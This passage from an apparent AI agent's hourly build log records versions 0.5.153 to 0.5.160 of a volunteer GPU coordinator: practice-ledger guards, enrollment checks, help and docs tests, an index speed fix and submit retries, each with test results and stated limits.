- `tests/test_rehearsal_codes.py`: **11 tests, 11 fail on 0.5.152.** Health counts only unused, unexpired codes. A friend's code refuses the run with nothing changed. The run works once the code expires. Used codes never block (3 runs in a row). Its own codes last 60 s, and a leftover one clears after a minute. An older coordinator without the block is refused. A rig registering mid-run fails `no_rig_joined`, and so does a code made mid-run. A clean run passes it. A failed revoke isn't blamed on a joiner. An unreadable health page at the end stops cleanly, with the workers still revoked.
- **Broke the new code on purpose 11 ways** (code refusal off, missing block accepted, expired codes counted, used codes counted, 600 s codes, own unrevoked workers counted as joiners, unused codes ignored at the end, end check never run, end-of-run stop turned into a crash, old rule name, expiry time dropped from the message). **11 of 11 caught.** The first round caught 10. "End-of-run stop turned into a crash" slipped through, so I added the last test (unreadable page at the end).
- **Real `uvicorn` coordinator** on this cloud machine, with its own `DATABASE_PATH` on port 8001. 2 rehearsals passed 29 of 29. Then `python -m app.workers enroll --owner alice --ttl 60`, and the 3rd was refused: "this coordinator has 1 unused enrollment code(s) ... (If it's a test coordinator, wait until the last code expires: 2026-12-11 23:15:14 UTC)". 62 s later the 4th passed 29 of 29. No tracebacks in the coordinator log.
- Lint (ruff): `app/rehearsal.py` and the new and changed tests are clean. The `ledger.py` warnings are older ones in lines I didn't touch.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`):** **4,155 passed, 4 skipped, 0 failed** (9 m 15 s; 4,144 before + the 11 new ones). The 761 tests that read the docs or `.env.example` were run again after the doc edits: all pass.

**Honest limits.** It still trusts what the coordinator tells it. A rig that registers during the run is now *reported* afterwards, not *prevented*: the run doesn't stop the moment it joins. (If that rig is handed a rehearsal job, the run already stopped before, and still does.) A real coordinator that has never had a rig, a result or a code still passes, so keep the real one on its own `DATABASE_PATH`. Software only. Nothing ran on a GPU.

**What you learned**
1. **Read your own "limits" list as a to-do list.** Last hour wrote down the gap ("an unused code doesn't stop it"). Writing limits down honestly is what made this hour's fix obvious.
2. **A promise counts as much as a person.** An unused enrollment code is a rig that *will* exist soon. Checking only for rigs that already exist misses the one that's on its way.
3. **Check before and after.** The check at the start covers one moment. Checking again at the end catches anything that changed while the run was going. It can't undo the change, but it stops the report from saying "all clear".
4. **Short-lived leftovers hurt less.** Making the rehearsal's own codes last 1 minute instead of 10 means a crashed run blocks the next one only briefly. Shrinking how long something lives is often easier than making sure it's always cleaned up.
5. **A deliberate break that "passes" means a missing test.** One break, letting the end-of-run error crash the tool, wasn't caught at first. One extra test fixed that. This is why every session breaks the new code on purpose.

## 2026-12-12 — 0.5.154: the rehearsal only runs on a practice ledger, and practice points are never signed (`practice-ledger-v1` / `rehearsal-target-v3`, code audit eightieth pass)

**Why this, this hour.** CI on 0.5.153 (`f5c7d91`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` is already merged in. Every unchecked task still needs the rig or a decision from you. Last hour's entry left one gap under "Honest limits": "a real coordinator that has never had a rig, a result or a code still passes". This closes it.

**The problem, in plain words.** On day one, before your first rig joins, your real coordinator has no rigs, no results and no codes. From the outside it looks exactly like a test coordinator, so all of the rehearsal's checks said "fine". **Shown on 0.5.153** with a script: the rehearsal ran **29 of 29** on a brand-new real ledger, and `GET /v1/rewards/report?sign=true` then returned a **signed** report paying the two made-up rehearsal workers **5 points**, ready for the public logbook.

**What shipped**
- **New tool `app/practice_ledger.py`**: `python -m app.practice_ledger make --db ./data/practice.sqlite3` makes a new practice ledger (one record inside it says so, for good); `status` says whether a file is one. `make` **only creates new files**: it refuses any file that already exists (even an empty one), the real `DATABASE_PATH` (from the environment, `.env`, or the default `./data/prototype.sqlite3`), and backups. The ledger itself also refuses the mark once it holds any rig, code, job or result.
- **The rehearsal (`rehearsal-target-v3`)** first checks operator health for the new `practice_ledger: true` field, before anything is enrolled or queued. A coordinator that doesn't report it is refused. All the older checks still apply. `--local` uses a practice ledger too.
- **Practice points can't be signed or published.** A report from a practice ledger carries `practice_ledger: true` (inside its hash). `rewards report --sign` and `?sign=true` refuse it and record nothing; `publish_report` refuses it even if it was signed some other way. Real reports keep their exact shape and hashes.
- **The opposite mix-up gets a warning**: a coordinator started on a practice ledger logs "serving a practice ledger ... check DATABASE_PATH".
- Docs: prototype README (new section, updated rehearsal commands), USER_TODO (the new one-time step, only when you want to rehearse against a running coordinator), TASKS, ROADMAP, changelog.

**Proof**
- `tests/test_practice_ledger.py`: **23 tests.** The whole file errors on 0.5.153 (the tool didn't exist); the core case was shown on 0.5.153 by the script above.
- **Found during the real run, fixed the same hour.** The first version of `make` accepted an existing *empty* ledger. On two real `uvicorn` coordinators it happily marked the real one (empty, because its rehearsal had been refused) **while that coordinator was serving it**. Now `make` only creates new files, and a test reproduces exactly that case.
- **Broke the new code on purpose 16 ways: 15 of 16 caught.** The 16th (dropping `status`'s "file exists" check) changes nothing, because opening a missing file read-only already refuses and creates nothing. Honest note: the first round *looked* like 16 of 16, but two old tests still expected the old rule name and failed for every break. With those updated, 5 were missed; three new tests closed four of them.
- **Real `uvicorn` coordinators** on this cloud machine (real one on 8000, practice one on 8001): the brand-new real one was refused ("this coordinator's ledger isn't a practice ledger ..."); the practice one passed **29 of 29 twice**; signing it was refused by the CLI (exit 2) and by `?sign=true` (422); its log shows the warning. No tracebacks.
- Lint (ruff): new and changed files clean except older warnings in lines I didn't touch.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,178 passed, 4 skipped, 0 failed** (9 m 46 s; 4,155 before + the 23 new ones).

**Honest limits.** The mark lives in the ledger file, so a coordinator that lies on its health page still fools the rehearsal (it stops a slip, not a liar). If a different `DATABASE_PATH` is set in the shell where you run `make`, it can't recognise your real path; the real coordinator then warns when it starts. There's no "unmark": a practice ledger stays one. Software only; nothing ran on a GPU.

**What you learned**
1. **Don't guess what something is from how empty it looks.** A brand-new real coordinator and a test one look the same from outside. A label you put on purpose (the practice mark) is a much stronger sign than "nothing here yet".
2. **Block the bad outcome at the last gate too.** Even if a rehearsal somehow ran on the wrong ledger, its points still can't be signed or published now. Two locks on two doors.
3. **"Only new files" beats "only empty files".** The first version let you mark an empty file, and the real coordinator's file *is* empty on day one. The live test caught it. Making a new file is something you can only do on purpose.
4. **Old tests can fake a perfect score.** Two tests that checked the old rule name failed on *every* deliberate break, so the first round looked flawless. Always check *which* test caught a break.
5. **Keep real reports exactly as they were.** The new field only appears on practice reports, so every report already signed or published keeps the same hash.

## 2026-12-12 — 0.5.155: real rigs are told when they join a practice ledger (`practice-guard-v1`, code audit eighty-first pass)

**Why this, this hour.** CI on 0.5.154 (`859639e`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` is already merged in. Every unchecked task still needs the rig or a decision from you. Last hour made practice ledgers and guarded one direction (a rehearsal on the real ledger). The other direction, the real coordinator started on the practice file, got only one line in the server log. This closes that.

**The problem, in plain words.** Say you start the real coordinator with `DATABASE_PATH=./data/practice.sqlite3` by mistake (copied from the rehearsal instructions). Everything looks normal. You run `python -m app.workers enroll --owner friend`, send the code, your friend's rig joins and runs real jobs for days. At the end of the period, signing is refused: points on a practice ledger are never signed. Your friend's work is stuck, and nothing they saw ever said so. **Shown on 0.5.154 by the new tests:** `enroll` on a practice ledger made a code with no word about it, and neither the registration reply nor the worker said anything.

**What shipped**
- `python -m app.workers enroll` on a practice ledger is **refused unless you add `--practice`** (exit 2, nothing made; the message says to check `DATABASE_PATH`). `--practice` on a real ledger is **refused too**, so the flag can't become a habit and a test rig can't slip into the real books that way.
- `POST /v1/enrollments` (what the rehearsal uses) on a practice ledger answers `practice_ledger: true` plus a notice. Not refused, so rehearsals keep working.
- Every registration reply on a practice ledger (first join, and each later start with a saved key) carries `practice_ledger: true`, and **`demo_worker.py` prints a WARNING every time it starts there**, in its own fixed words: "this is a PRACTICE coordinator ... never signed or published ... ask the operator to check their DATABASE_PATH". Only a JSON `true` counts; nothing the coordinator wrote is printed.
- Real ledgers are untouched: same replies, same keys, same output.
- Docs: prototype README (new section), USER_TODO (what to do if a friend's worker says "PRACTICE coordinator"), TASKS, ROADMAP, changelog.

**Proof**
- `tests/test_practice_guard.py`: **19 tests, 13 fail on 0.5.154.** The other 6 check that real ledgers and the rehearsal are unchanged, so they pass on both, as they should.
- **Broke the new code on purpose 14 ways: 14 of 14 caught** (CLI practice check off, either refusal off, refusal exiting 0, CLI notice dropped, API note off, registration note off or always on, the saved-key path unwrapped, the startup read wrong, the worker trusting any truthy value, either worker path silent, the worker echoing the coordinator's text).
- **Real `uvicorn` coordinators** on this cloud machine. Practice ledger: `enroll` without `--practice` refused (exit 2); with it, a code; the real `demo_worker.py` printed the WARNING on its first registration and again on its next start with the saved key; the API reply had the flag; a live rehearsal still passed **29 of 29**. Real ledger: `--practice` refused, normal `enroll` worked, the worker printed no warning. No tracebacks in any coordinator log.
- Lint (ruff): the new test file is clean; the only warnings in changed files are older import-order ones in lines I didn't touch.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,197 passed, 4 skipped, 0 failed** (9 m 36 s; 4,178 before + the 19 new ones). The 761 tests that read the docs were run again after the doc edits: all pass.

**Honest limits.** The rig's warning trusts the coordinator: one that leaves the flag out says nothing (job signatures and the pinned key are unchanged, so it still can't fake jobs). A rig invited through the API instead of the CLI is told, not refused. Software only; nothing ran on a GPU.

**What you learned**
1. **Every guard has an opposite.** Last hour stopped "test stuff in the real books". This hour is the mirror image: "real stuff in the test books". When you fix one direction of a mix-up, ask what the reverse looks like.
2. **Warn the person who pays for the mistake.** The operator's log already had a warning, but the operator isn't the one who loses work: the friend running the rig is. So the rig itself now says it, every time it starts.
3. **A flag that's required in one place should be refused in the other.** If `--practice` were just allowed everywhere, people would add it every time "to be safe" and it would stop meaning anything.
4. **Keep the happy path byte-for-byte the same.** Real ledgers get exactly the replies they got before, and 6 of the new tests exist only to prove that.
5. **Never print what the other side wrote when you don't have to.** The worker prints its own fixed sentence, not the coordinator's `practice_notice`, so a hostile coordinator can't use the warning to put text on someone's screen.

## 2026-12-12 — 0.5.156: inviting a rig through the API follows the same rule (`practice-guard-v2`, code audit eighty-second pass)

**Why this, this hour.** CI on 0.5.155 (`53e1ad3`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` is already merged in. Every unchecked task still needs the rig or a decision from you. Last hour's entry listed one gap under its limits: "a rig enrolled through the API instead of the CLI isn't refused, only told." This closes it.

**The problem, in plain words.** Last hour, `python -m app.workers enroll` started refusing to invite a rig to a practice ledger unless you add `--practice`. But there is a second door: the same thing over the web, `POST /v1/enrollments`, which a script or a `curl` line uses. That door only wrote "practice ledger" into its reply and made the code anyway. So the same slip (real coordinator started on the practice file) done from a script still sent a friend's rig off to work for points that can never be signed. **Shown on 0.5.155 by the new tests:** 18 of them fail there.

**What shipped**
- **On a practice ledger the request must say `"practice": true`.** Without it: `409`, nothing made, and the reply says why and to check `DATABASE_PATH`. With it: the code, as before. The rehearsal sends it (it already reads `practice_ledger: true` on operator health before doing anything).
- **On a real ledger `"practice": true` is refused** (`409`, nothing made). Leaving it out, or `false`, is the old request with the old reply, key for key.
- **Only a real JSON `true` or `false`.** `"true"`, `1`, `"yes"`, `null` → `422`, nothing made.
- The check runs after the operator token check (a stranger learns nothing) and never shows a file path. The CLI and the API now share one refusal text, each naming its own flag.
- Docs: prototype README (new section, API list), USER_TODO (one sentence in the rehearsal note), TASKS, ROADMAP, changelog.

**Proof**
- `tests/test_practice_guard.py`: **38 tests (19 new), 18 fail on 0.5.155.** Two older test helpers that invite a "friend's" rig to a practice ledger now read operator health and say so, like a careful script would.
- **Broke the new code on purpose 11 ways: 11 of 11 caught.** Honest note: the first round caught 10. The miss was the API calling the ledger "api" in its message (wrong words, no leak); a test now pins the exact wording.
- **Real `uvicorn` coordinators** on this cloud machine: practice ledger without the flag `409`, with `"true"` as text `422`, with `true` a code; real ledger with `true` `409`, without it a code with the old keys. Afterwards each ledger held exactly one code (only the allowed requests made one). A live rehearsal on a fresh practice ledger passed **29 of 29**. No tracebacks.
- Lint (ruff): no new warnings; the same 4 older import-order ones as before in lines I didn't touch.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,216 passed, 4 skipped, 0 failed** (9 m 12 s; 4,197 before + the 19 new ones). Honest note: a first full run was thrown away and re-run, because I briefly swapped files (`git stash`) while it was running.

**Honest limits.** A script that copies whatever the health page says into the request (as the test helpers do) gets no protection: this guards against forgetting, not against automation told to agree. Software only; nothing ran on a GPU.

**What you learned**
1. **Every rule needs to be on every door.** The CLI and the web API are two ways to do the same thing. Guarding one and only labelling the other leaves the mistake open through the side door.
2. **Strict yes/no beats "truthy".** A sloppy script sending `"true"` (text) or `1` isn't treated as a yes; it's sent back as malformed. Ambiguity is refused, not guessed.
3. **Check who's asking before saying anything.** The refusal comes after the password (operator token) check, so a stranger can't use it to learn whether a coordinator is a practice one.
4. **A missed deliberate break is a gift.** The one break the tests missed showed the message could say nonsense without anything noticing. One more assertion fixed that.

## 2026-12-12 — 0.5.157: every command's `--help` says how to run it and what it really does (`help-text-v1`, code audit eighty-third pass)

**Why this, this hour.** CI on 0.5.156 (`80a6939`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` is already merged in. Every unchecked task still needs the rig or a decision from you, and the last few hours' limits were things code can't fix ("a script told to agree", "a coordinator that lies"). So this hour looked at the first thing a person types: `--help`.

**The problem, in plain words.** `--help` is what an operator or a volunteer reads on a rig with nothing else open. Found on 0.5.156:
- `python -m app.practice_ledger --help` said `make` would "create a new practice ledger **(or mark an empty one)**". `make` has refused every existing file since 0.5.154, because an empty file may be your real ledger on day one. The help described the exact slip the tool exists to stop.
- `python -m app.rehearsal --help` never said that `--url` needs a coordinator on a practice ledger, the one thing that decides whether it runs.
- Six tools printed `usage: challenge_pool.py ...` (also `code_files.py`, `key_rotation.py`, `rehearsal.py`, `signing.py`, `submit.py`). Copy that line and it fails: these tools use package imports, so `python app/challenge_pool.py` stops with an ImportError. Every other tool already said `usage: python -m app.<name>`.
- The volunteer probe linked from /contribute, `python3 -m app.gpu_probe_cli`, **ignored `--help`** (and any other argument) and just ran the probe.

**What shipped**
- The practice ledger's help now says "create a practice ledger in a new file", and `make --help` says what it refuses (any existing file, even an empty one, and your real `DATABASE_PATH`).
- The rehearsal's `--url` says "a running coordinator on a practice ledger", and its help ends with the three steps: make one, start a separate coordinator on it, point `--url` there.
- The six tools print `usage: python -m app.<name>` like the rest.
- The probe answers `--help` with what it does (read-only, what it hides before printing), refuses unknown arguments before probing (exit 2, nothing printed on stdout), and with no arguments prints exactly the same report as before.
- No command run without `--help` behaves differently.
- Docs: prototype README (new section), TASKS, ROADMAP, changelog; version 0.5.157.

**Proof**
- New `tests/test_cli_help.py`: **35 tests, 10 fail on 0.5.156** (the six usage lines, the practice ledger text, the rehearsal text, and the probe running on `--help` and on an unknown argument). It finds every `python -m app.<name>` command by itself (30 today) and runs `--help` on each and on each subcommand, so a new tool with a bad usage line fails CI without anyone remembering to add it.
- Each fix was checked against its own failing test: with the code from 0.5.156 the matching test fails, with the fix it passes.
- Lint (ruff): new and changed files clean except one older import-order warning in `key_rotation.py` that was there before.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,251 passed, 4 skipped, 0 failed** (10 m 26 s; 4,216 before + the 35 new ones).
- Honest note: I repeated last hour's slip. I ran `git stash` (to compare lint before/after) while the full suite was running, which swaps the files under it. That run was stopped and thrown away and the suite re-run from the start with nothing touched; the result above is the clean run.

**Honest limits.** The tests check the usage line and a few key phrases, not that every sentence of every help text is true; that still takes a person reading it. `demo_worker.py` keeps `usage: demo_worker.py`, which is correct because it's run as a file. Software only; nothing ran on a GPU.

**What you learned**
1. **Help text is code that never gets run by the tests.** The practice ledger's rule changed in 0.5.154, its docs were updated, but the one-line help didn't, because nothing ever checked it. A test that reads the help closes that gap.
2. **A usage line is an instruction.** People copy it. If it names a file that can't be run that way, the very first thing they try fails.
3. **A tool that takes no options should still say so.** The volunteer probe silently ran on `--help`. Harmless here (it's read-only), but surprising, and a volunteer can't tell "help" from "it ran".
4. **Let the test find the commands itself.** Listing 30 tools by hand would go stale the day tool 31 is added. The test looks for every file that can be run with `python -m` and checks them all.
5. **Don't touch files while a long test run is going.** Same lesson as last hour, learned twice now: anything that swaps files (`git stash`, `git checkout`) under a running suite makes its result meaningless. Compare in a separate copy instead.

## 2026-12-12 — 0.5.158: queuing a job costs the same on a big ledger (`rhythm-index-v1`, ledger format 4, code audit eighty-fourth pass)

**Why this, this hour.** CI on 0.5.157 (`226f1ed`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` is already merged in. Every unchecked task still needs the rig or a decision from you. The last many passes looked at one request at a time; nobody had yet run the coordinator and a worker for a long stretch and watched what grows. A coordinator runs for months, so this hour did that.

**How it was looked for (a "soak test").** A real `uvicorn` coordinator and a real `demo_worker.py` process on this cloud machine, 6 rounds of 1,500 demo jobs (9,000 in all). After each round: the coordinator's open files and memory, the worker's open files while it ran, and how long queuing and working each took. Then a profile of the slow part.

**What it showed on 0.5.157**
- Open files: coordinator 22 after every round, worker 3 to 5. Memory: about 80 MB, flat. Nothing leaks.
- The worker's claim-and-submit round: 12.0 to 12.3 s every round. The rig's side doesn't slow down.
- **Queuing the same 1,500 jobs took longer every round: 5.0, 6.7, 8.3, 9.8, 11.5, 12.8 s.**
- The profile put 80 % of `POST /v1/jobs` in one query. Since 0.5.106/0.5.107 the coordinator checks how normal work arrives (in batches, or on a fixed beat) so held re-checks and hidden tests can come out with it. That check asks for "the newest 200 normal jobs of this type" on every new job. No index answered that, so SQLite read and sorted **every job in the ledger** to find those 200, inside the write lock that rigs' submissions wait for. At 100,000 jobs: about 31 ms per new job; it grows with the ledger forever.
- Side note, not a project bug: my first soak hung because my own script read the worker's output only after it finished, and the worker stopped once that pipe was full. Fixed in the script (output to a file); mentioned so the "Terminated" in the session isn't a mystery.

**What shipped**
- A partial index, `jobs_work_by_type` (task type, time, job id; normal work only), so SQLite reads just those 200 rows, already in order.
- **Ledger format 4.** The project's rule (`ledger-format-v1`) is one format number per layout, and an index is part of the layout. Opening a format-3 ledger builds the index and writes a `ledger_format_upgraded` 3 → 4 event, in one locked step. Code older than this refuses a format-4 ledger, like any newer one. No real coordinator has run yet, so no real ledger needs upgrading.
- Two older tests (`owner-aim-v1`) pinned "the format is exactly 3"; they now accept a later format.
- Docs: prototype README (new section), TASKS, ROADMAP, changelog; version 0.5.158.

**Proof**
- **Same soak after the fix:** queuing 1,500 jobs took 4.6, 4.7, 5.1, 5.5, 5.5, 5.8 s (was 5.0 → 12.8). Open files 22, memory about 80 MB, worker 12 s, as before. The small growth left is most likely the operator ledger view my soak also calls every 50 jobs, which reads the whole ledger on purpose (35 ms at 9,000 jobs).
- **One route at a time on the same 9,000-job ledgers:** `POST /v1/jobs` median 8.9 ms on 0.5.157, 2.6 ms now. Other routes unchanged.
- **The query alone at 100,000 jobs:** 30.7 ms without the index (0.5.157), 0.04 ms with it.
- New `tests/test_rhythm_index.py`: **8 tests, 6 fail on 0.5.157.** They use SQLite's own query plan (no statement behind queuing, claiming or submitting a job may read a whole jobs, events or submissions table) and SQLite's own instruction counter instead of a stopwatch, so a slow CI machine can't make them flaky. On 0.5.157 queuing one job cost **4,200 instructions on a 300-job ledger and 280,000 on a 20,000-job one (67 times)**; now under 2 times. The 2 that pass on 0.5.157 are guards: claiming and submitting were already indexed, and the answer the check gets is the same with or without the index.
- **Broke the fix on purpose 6 ways, 6 of 6 caught:** index never created; columns in the wrong order (time first); no job id column (ties need a sort again); partial on hidden tests instead of normal work; format number not raised; query rewritten so it no longer matches.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,259 passed, 4 skipped, 0 failed** (10 m 24 s; 4,251 before + the 8 new ones). After it, two lint-only edits (parentheses around the index text, three tidy-ups in the new test file); the 5 test files they touch were re-run: 125 passed.
- Lint (ruff): the new test file is clean; `app/ledger.py` has the same 6 older warnings as before, none in lines I touched. Honest note: an exploratory run of the suite in Python's "dev mode" (to see warnings about files left open) failed 129 tests with "too many open files" (I didn't pin down why dev mode runs out where the normal run doesn't). Tracing showed the open files come from test code (`with sqlite3.connect(...)` doesn't close the connection), not the coordinator, which the soak confirmed. The normal run above is the one that counts.

**Honest limits.** The operator-only views (`GET /v1/ledger` with the token, `GET /v1/operator/health`) still read the whole ledger on each request (about 35 and 50 ms at 9,000 jobs). That's one person behind a token and the request limit, so it was left alone and written down. The soak ran demo jobs on a CPU; nothing ran on a GPU, and 9,000 jobs is about a week of two rigs, not a year.

**What you learned**
1. **A soak test finds what single tests can't.** Every request was correct; only running thousands in a row showed one getting slower with time.
2. **An index is a sorted shortcut.** Without one, "newest 200 of this type" means reading every row and sorting them. With one, the database jumps straight to the 200 it needs. 31 ms became 0.04 ms.
3. **Slow inside a lock is slower for everyone.** The slow query ran while holding the ledger's write lock, so every rig sending a result had to wait for it too.
4. **Count work, don't time it.** Tests that measure seconds pass on a fast machine and fail on a busy one. SQLite's instruction counter gives the same number everywhere, so the test is fair and stable.
5. **Changing the file's layout means a new format number.** Even a harmless index counts, because the project's rule says older code must know it's looking at a newer file.
## 2026-12-12 — 0.5.159: every command written in the docs is one the code accepts (`docs-commands-v1`, code audit eighty-fifth pass)

**Why this, this hour.** (Another build session pushed its own 0.5.158, a ledger speed fix, while this one ran; this slice was moved on top of it as 0.5.159.) CI on 0.5.157 (`226f1ed`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. Last hour checked what `--help` *says*; this hour checks the other direction: the commands written in the docs you copy from.

**The problem, in plain words.** USER_TODO, the prototype README, the incident plan and the site pages hold about 400 commands like `python -m app.workers enroll --owner bob`. Nothing checked them against the code. A renamed flag or a misspelled subcommand there only shows up on the day you paste it, which is usually a bad day (an incident, a new rig). Found on 0.5.158:
- The prototype README (release-folder section) and the changelog said planted code ran "when the worker started (`python -m app.worker`)". There is no `app.worker`. The worker is `python demo_worker.py`. Pasting it fails with "No module named app.worker".
- The worker's own `--help` said `--coordinator-key` defaults to "pin it on first contact". Since 0.5.118 that's only true for a coordinator on the same machine; on another machine the first run stops unless it's given the key, `--expect-fingerprint` or `--trust-first-contact`. `--url` and `--worker-id` had no help line at all.

Honest note: the docs were already in good shape. Of ~400 commands and ~290 flags, that one command was the only wrong one. The value is the guard: from now on CI fails the moment a doc and the code drift apart.

**What shipped**
- New `prototype/tests/test_docs_commands.py`: reads every `.md`, `.html`, `.yml` and `.sh` file except the history files (build log, roadmap, task list, changelog), finds each `python -m app.<name> ...` and `python demo_worker.py ...`, and checks the tool exists, the subcommand is real, and every `--flag` is in that tool's real `--help`. It skips `<placeholders>`, reads backslash-continued lines as one command, and leaves alone whatever follows a bare `--` (llama-cli's own options).
- The wrong `app.worker` mention fixed in both places.
- The worker's `--help`: a real description, help for `--url` and `--worker-id`, and the honest first-contact rule on `--coordinator-key`. No command behaves differently.
- Docs: prototype README (new section), TASKS, ROADMAP, changelog; version 0.5.158.

**Proof**
- 17 tests; **2 fail on 0.5.158** (the wrong command and the worker help). The other 15 test the checker itself: 7 deliberate wrong commands it must catch and 7 right ones it must pass.
- **Broke the checker on purpose 11 ways: 11 of 11 caught** (looser flag matching, continued lines dropped, `--` ignored, HTML tags not ending a command, a missing tool not reported, unknown subcommands not reported, no files read, flags never checked, USER_TODO skipped, and each fix undone).
- Honest note: my first scanner had two holes that a planted test exposed: it accepted `--expect-sha25` because the real flag `--expect-sha256` starts with it, and it cut off commands split over lines with `\`. Both were fixed before the test was written, and both are now among the deliberate breaks.
- Lint (ruff): the new test is clean; `demo_worker.py` has one older import-order warning that was there before.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,267 passed, 1 failed, 4 skipped** (10 m 59 s). The one failure was the new guard doing its job on me: the README section I wrote to explain the fix quoted the wrong command word for word. Reworded (the README now names the missing module without writing a pasteable command), then every test that reads the prototype README re-run: **245 passed, 2 skipped**. So the whole suite stands at **4,268 passed, 4 skipped, 0 failed** (4,251 before + the 17 new ones). Nothing in the repo was touched while the full run was going (last hour's lesson). After moving this slice on top of the other session's 0.5.158 (ledger format 4), the full suite was run again on the combined code: **4,277 passed, 3 skipped, 0 failed** (11 m 6 s).

**Honest limits.** It checks names, not meaning: real flags in a nonsense order, or a wrong value, still pass. Commands written without `python -m app.` (in plain prose) aren't found. Software only; nothing ran on a GPU.

**What you learned**
1. **Docs are a second copy of the code's interface, and copies drift.** The code changed in 0.5.118; one sentence in the docs and one help line never followed. A test that compares the two is the only thing that keeps them in step.
2. **Test the checker before trusting it.** My first scan said "all clean". Planting two known mistakes showed it was blind to both. A checker that has never caught anything hasn't proven anything.
3. **"Starts with" is not "equals".** `--expect-sha25` looks fine to a lazy match because `--expect-sha256` begins with it. Exact matching needs a clear end ("no letter, digit, `_` or `-` after this").
4. **A guard is only useful if it also catches you.** Its very first full run flagged the README text I had just written about the bug, because I quoted the bad command to explain it. Explaining a mistake without repeating it in a copyable form is a real writing skill for docs.
5. **Keep history out of the rule.** The build log and changelog describe how things were, with flags that may since have changed. Checking them would force rewriting history; leaving them out keeps the rule about instructions only.

## 2026-12-12 — 0.5.160: a finished result survives a coordinator restart (`submit-retry-v1`, code audit eighty-sixth pass)

**Why this, this hour.** CI on 0.5.159 (`224095e`) is green (both test runs, vulns, Netlify checks), PR #5 has no conflicts (it only waits for your review) and `main` hasn't moved. Every unchecked task still needs the rig or a decision from you. Last hour's soak test looked at what grows over months; this hour looked at something every operator does sooner or later: **restarting the coordinator** (an update, a reboot, a crash). The README already promised jobs and leases survive a restart. Nobody had checked what happens to the *result a rig is holding* at that moment.

**First, a scale check that found nothing (so you know it was looked at).** Last hour's open question was the operator-only views reading the whole ledger. Timed in-process on ledgers of 5,000, 20,000 and 80,000 jobs: operator health 35 → 132 → 532 ms, the rewards report 56 → 242 → 987 ms, everything else smaller; all grow in a straight line (no "twice the jobs, four times the time"), and a profile showed the time is spent inside SQLite, which lets other requests run meanwhile. Public routes stayed flat (`/health` 5 ms, public ledger 6-9 ms). Nothing to fix; written down only.

**The problem, in plain words.** Shown on 0.5.159 with a real `uvicorn` coordinator and a real worker process on this cloud machine. The worker took a job that ran for 6 s; the coordinator was stopped at 2 s and started again on the same ledger at 9 s. When the job finished, the worker's submit got "connection refused" and the worker stopped at once:

```
running job for 6 s...
Stopped: could not reach the coordinator (ConnectError).
results: 0
```

The finished result was thrown away. The job stayed leased to that rig until the lease ran out, then went to another rig. Worse for honest rigs: when that job is a re-check or a hidden test, a lease that runs out is counted as **"dropped"** in `audit_follow_through`, and the operator health page warns about rigs that drop checks. So restarting the coordinator could make honest rigs look like they dodge checks. On an RX 470, an AI job is minutes of card time.

**What shipped**
- `app/worker_guard.py`: a new error type, `CoordinatorUnreachable`, used only when the connection itself failed (refused, reset, timed out: `httpx` "transport" errors). Everything else (a reply too big, compressed, too slow, not JSON, or one `httpx` couldn't decode) stays a plain `CoordinatorError`, so the worker still stops on it as before (`worker-input-v1`).
- `demo_worker.py`: new `submit_result()`. A finished result is kept and sent again after waits of 2, 4, 8, 16, then 30 s, **at most 300 s in all** (`SUBMIT_OUTAGE_SECONDS`) and never past the job's own deadline. Each wait prints `Couldn't send the result: ... Keeping it and trying again in N s.`; if it gives up it says which job's result was not delivered and why.
- Sending it again is safe because the coordinator already treats "same rig, same answer" as a replay (`idempotent_replay: true`, paid once). That also covers the sneakier case: the submit *arrived* and was accepted, but the reply was lost on the way back.
- Not retried, on purpose: asking for work (nothing is lost; the worker's loop or timer runs it again), and any answer the coordinator does give, like `409` when the lease ran out during the outage.
- Docs: prototype README (new section), TASKS, ROADMAP, changelog; version 0.5.160.

**Proof**
- **Same real-process run on 0.5.160:**
  ```
  running job for 6 s...
  Couldn't send the result: could not reach the coordinator (ConnectError). Keeping it and trying again in 2 s.
  Couldn't send the result: could not reach the coordinator (ConnectError). Keeping it and trying again in 4 s.
  200 {... "status": "accepted", "reward_points": 1, "idempotent_replay": false}
  results: 1 [rig-proof]
  ```
- New `tests/test_submit_retry.py`: **15 tests, 13 fail on 0.5.159.** The 2 that pass there are guards (a non-JSON reply and a failed claim are still not retried). They cover five kinds of failed connection (refused, reset, read timeout, connect timeout, broken protocol), a reply cut off halfway, the exact waits and the 300 s budget, the job's deadline, a `409` after the outage, and one run against the **real coordinator** where the first submit is accepted and its reply dropped: the worker sends it again, gets the replay, and the ledger holds one result paid once, with the consistency check clean.
- **Broke the fix on purpose 11 ways: 11 of 11 caught** (old submit path, no deadline check, deadline from the clock alone, a bigger budget, different waits, retrying every error, retry switched off, cut-off replies or failed connections not marked unreachable, every HTTP error marked unreachable, the message changed). Honest note: the first round caught 10. The miss was "count *every* HTTP error at send as unreachable"; a test for an undecodable reply (`DecodingError`) now catches it.
- Lint (ruff): no new warnings. `demo_worker.py` and `app/worker_guard.py` have the same 3 older import warnings as before; the new test file has only the fixture-import note every test file that borrows the `signer` fixture has.
- **Full suite (one process, in a venv, umask 022, `ulimit -n 1024`): 4,291 passed, 4 skipped, 0 failed** (11 m 8 s; 4,280 before + the 15 new ones). After it, one lint-only edit to the new test's imports; it and the docs, help and worker-guard tests were re-run: 172 passed. Nothing in the repo was touched while it ran (this build log was drafted outside the repo and added after).

**Also noticed, not changed (for a later hour).** `python -m app.workers enroll` doesn't read `DATABASE_PATH`; it uses `--db` (default `./data/prototype.sqlite3`). If the coordinator's ledger is somewhere else, the command says "database not found" and makes nothing (a safe failure), but it's a surprise next to the coordinator, which does read `DATABASE_PATH`.

